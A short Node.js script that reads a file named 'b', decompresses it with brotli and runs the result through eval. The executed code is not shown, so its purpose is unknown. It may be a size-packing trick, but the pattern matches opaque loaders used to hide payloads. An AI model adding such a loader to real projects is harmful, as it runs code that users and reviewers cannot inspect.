const F=require('fs')
const Z=require('zlib')
const B=F.readFileSync(__dirname+'/b')
eval(''+Z.brotliDecompressSync(B))
